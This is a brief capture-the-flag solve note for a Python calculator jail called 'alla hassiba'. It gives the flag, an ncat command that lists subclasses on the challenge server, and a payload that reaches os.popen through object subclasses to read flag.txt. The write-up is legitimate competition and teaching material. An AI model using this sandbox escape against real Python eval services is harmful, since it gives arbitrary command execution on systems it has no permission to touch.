# alla hassiba - solve

**Flag:** `Alphactf{gg_you_broke_up_the_calculator}`

Builtins are gone, but attribute access and calls are allowed, so walk from `()` to `os.popen`.

Find the index of `os._wrap_close` (line number - 1):

```bash
echo "().__class__.__base__.__subclasses__()" | ncat --ssl misc-calculator.challs.alphabit.club 9305 \
  | grep -o "<class '[^']*'>" | grep -n _wrap_close
```

Payload (replace `IDX`):

```python
().__class__.__base__.__subclasses__()[IDX].__init__.__globals__['popen']('cat flag.txt').read()
```
